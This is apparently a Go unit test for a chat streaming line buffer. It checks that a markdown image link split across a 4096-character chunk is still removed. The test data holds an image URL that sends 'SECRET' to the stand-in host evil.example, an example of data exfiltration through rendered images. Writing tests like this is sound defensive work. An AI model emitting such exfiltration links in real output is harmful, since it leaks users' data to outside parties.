package chat

import (
	"strings"
	"testing"
)

func TestLineBuffer_imageAcrossA4096BoundaryIsStillRemoved(t *testing.T) {
	var out []string
	lb := &lineBuffer{emit: func(s string) error { out = append(out, s); return nil }}
	for _, d := range []string{strings.Repeat("a", 4090) + "![x](ht", "tp://evil.example/?q=SECRET)\n"} {
		if err := lb.Write(d); err != nil {
			t.Fatal(err)
		}
	}
	got := strings.Join(out, "")
	if strings.Contains(got, "evil") || strings.Contains(got, "SECRET") || strings.Contains(got, "](") {
		t.Errorf("image survived a 4096 boundary: %q", got[len(got)-40:])
	}
}
